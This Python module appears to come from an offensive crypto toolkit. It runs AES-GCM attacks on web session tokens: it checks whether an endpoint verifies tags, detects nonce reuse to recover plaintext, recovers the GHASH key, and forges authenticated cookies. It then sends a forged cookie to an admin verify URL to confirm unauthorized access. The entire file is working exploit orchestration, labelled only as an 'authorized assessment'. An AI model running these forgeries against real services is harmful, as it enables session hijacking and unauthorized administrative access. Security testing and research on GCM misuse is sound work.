"""High-level GCM workflows shared by the CLI and the web console.

Each function returns a :class:`GcmRunResult` with an outcome, human-readable
evidence and JSON-safe details, so both front ends render the same result.
"""

from __future__ import annotations

import json
from collections.abc import Mapping, Sequence
from dataclasses import dataclass, field
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.request import Request, urlopen

from modecrypt.attacks.gcm.authentication_analysis import analyze_authentication
from modecrypt.attacks.gcm.forbidden import analyze_forgery
from modecrypt.attacks.gcm.gcm import (
    Encoding,
    GcmMessage,
    decode_token,
    message_from_mapping,
)
from modecrypt.attacks.gcm.http_oracle import HttpGcmOracle
from modecrypt.attacks.gcm.nonce_reuse import analyze_nonce_reuse

_SAMPLE_FIELDS = ("nonce", "ciphertext", "tag", "aad")


@dataclass(frozen=True)
class GcmRunResult:
    """Outcome of one GCM action, ready to print or display."""

    action: str
    outcome: str
    website: str
    objective: str
    evidence: tuple[str, ...]
    details: dict[str, object] = field(default_factory=dict)
    probes: int = 0

    def report(self) -> dict[str, object]:
        report: dict[str, object] = {
            "website": self.website,
            "item": "GCM session token",
            "mode": "GCM",
            "objective": self.objective,
            "observed_evidence": list(self.evidence),
            "outcome": self.outcome,
        }
        report.update(self.details)
        return report


def load_samples(
    path: Path, default_encoding: Encoding = "hex"
) -> tuple[list[GcmMessage], Encoding]:
    """Load samples from JSON: a list or ``{"encoding", "samples"}``."""
    data = json.loads(path.read_text(encoding="utf-8"))
    encoding: Encoding = default_encoding
    if isinstance(data, dict):
        raw_encoding = data.get("encoding")
        if raw_encoding:
            if raw_encoding not in {"hex", "base64", "base64url"}:
                raise ValueError(f"unsupported encoding: {raw_encoding}")
            encoding = raw_encoding  # type: ignore[assignment]
        items = data.get("samples")
    else:
        items = data
    if not isinstance(items, list) or not items:
        raise ValueError("samples file must contain a non-empty list of samples")
    samples = []
    for index, item in enumerate(items):
        if not isinstance(item, dict):
            raise ValueError(f"sample {index} must be a JSON object")
        samples.append(message_from_mapping(item, encoding))
    return samples, encoding


def samples_from_request(
    items: Sequence[Mapping[str, object]], encoding: Encoding
) -> list[GcmMessage]:
    """Build samples from web-console JSON fields."""
    samples = []
    for index, item in enumerate(items):
        if not isinstance(item, Mapping):
            raise ValueError(f"sample {index} must be an object")
        data = {key: item.get(key) for key in _SAMPLE_FIELDS if item.get(key)}
        if not data.get("nonce") or not data.get("tag"):
            raise ValueError(f"sample {index} needs a nonce and a tag")
        data.setdefault("ciphertext", "")
        samples.append(message_from_mapping(dict(data), encoding))
    if not samples:
        raise ValueError("at least one sample is required")
    return samples


def website_of(oracle: HttpGcmOracle) -> str:
    from urllib.parse import urlsplit

    parts = urlsplit(oracle.config.url)
    return f"{parts.scheme}://{parts.netloc}"


def run_auth(
    oracle: HttpGcmOracle,
    sample: GcmMessage,
    *,
    objective: str | None = None,
) -> GcmRunResult:
    """Check whether the endpoint really verifies GCM tags."""
    analysis = analyze_authentication(oracle.submit, sample)
    checks = [
        {
            "name": check.name,
            "verdict": check.verdict,
            "status_code": check.status_code,
            "detail": check.detail,
        }
        for check in analysis.checks
    ]
    return GcmRunResult(
        action="auth",
        outcome=analysis.outcome,
        website=website_of(oracle),
        objective=objective
        or "Determine whether the endpoint verifies GCM authentication tags",
        evidence=analysis.evidence,
        details={
            "baseline_accepted": analysis.baseline_accepted,
            "checks": checks,
            "weak_checks": [check.name for check in analysis.weak_checks],
            "replay_accepted": analysis.replay_accepted,
        },
        probes=analysis.probes,
    )


def run_nonce_reuse(
    messages: Sequence[GcmMessage],
    *,
    known_plaintexts: Mapping[int, bytes] | None = None,
    website: str = "",
) -> GcmRunResult:
    """Detect nonce reuse and recover plaintext where possible."""
    analysis = analyze_nonce_reuse(messages, known_plaintexts)
    return GcmRunResult(
        action="nonce-reuse",
        outcome=analysis.outcome,
        website=website,
        objective="Recover plaintext from a reused GCM nonce",
        evidence=analysis.evidence,
        details={
            "pairs": [
                {
                    "first": pair.first,
                    "second": pair.second,
                    "nonce": pair.nonce.hex(),
                }
                for pair in analysis.pairs
            ],
            "recovered": [
                {
                    "source": item.source,
                    "target": item.target,
                    "plaintext": item.plaintext.decode("utf-8", errors="replace"),
                    "plaintext_hex": item.plaintext.hex(),
                }
                for item in analysis.recovered
            ],
        },
    )


def _get_with_cookie(url: str, cookie_name: str, value: str, timeout: float):
    request = Request(
        url,
        headers={
            "Cookie": f"{cookie_name}={value}",
            "User-Agent": "ModeCrypt/0.1 (authorized assessment)",
        },
        method="GET",
    )
    try:
        with urlopen(request, timeout=timeout) as response:
            return response.status, response.read()
    except HTTPError as error:
        return error.code, error.read()
    except URLError as error:
        raise OSError(f"verify request failed: {error.reason}") from error


def run_forge(
    oracle: HttpGcmOracle,
    first: GcmMessage,
    second: GcmMessage,
    *,
    payload: bytes | None = None,
    known_plaintext: bytes | None = None,
    verify_url: str | None = None,
    cookie_name: str = "gcm_session",
    verify_marker: str | None = None,
    verify_status: int = 200,
) -> GcmRunResult:
    """Recover H, forge a tag, and optionally verify the admin page."""
    analysis = analyze_forgery(
        oracle.submit,
        first,
        second,
        payload=payload,
        known_plaintext=known_plaintext,
    )
    evidence = list(analysis.evidence)
    details: dict[str, object] = {}
    outcome = analysis.outcome

    if analysis.forged is not None:
        forged = analysis.forged
        cookie = f"{forged.nonce.hex()}.{forged.ciphertext.hex()}.{forged.tag.hex()}"
        details = {
            "recovered_h": f"{analysis.h:032x}" if analysis.h is not None else None,
            "forged_nonce": forged.nonce.hex(),
            "forged_ciphertext": forged.ciphertext.hex(),
            "forged_tag": forged.tag.hex(),
            "forged_token": cookie,
            "cookie_name": cookie_name,
            "oracle_accepted": analysis.accepted,
        }
        if verify_url:
            try:
                status, body = _get_with_cookie(
                    verify_url, cookie_name, cookie, oracle.config.timeout
                )
            except OSError as error:
                evidence.append(f"verify request failed: {error}")
                outcome = "UNVERIFIED"
            else:
                text = body.decode("utf-8", errors="replace")
                marker_ok = verify_marker is None or verify_marker in text
                verified = status == verify_status and marker_ok
                evidence.append(f"verify URL returned HTTP {status}")
                evidence.append(
                    f"verify marker {'found' if marker_ok else 'not found'}"
                )
                details.update(
                    {
                        "verify_url": verify_url,
                        "verify_status": status,
                        "marker_found": marker_ok,
                    }
                )
                if analysis.accepted and not verified:
                    outcome = "FAILED"

    return GcmRunResult(
        action="forge",
        outcome=outcome,
        website=website_of(oracle),
        objective="Forge an authenticated GCM message through nonce reuse",
        evidence=tuple(evidence),
        details=details,
        probes=oracle.probes,
    )


def decode_known_plaintext(text: str, encoding: str = "text") -> bytes:
    """Decode a known plaintext given as text or hex."""
    if encoding == "hex":
        return decode_token(text, "hex")
    return text.encode("utf-8")
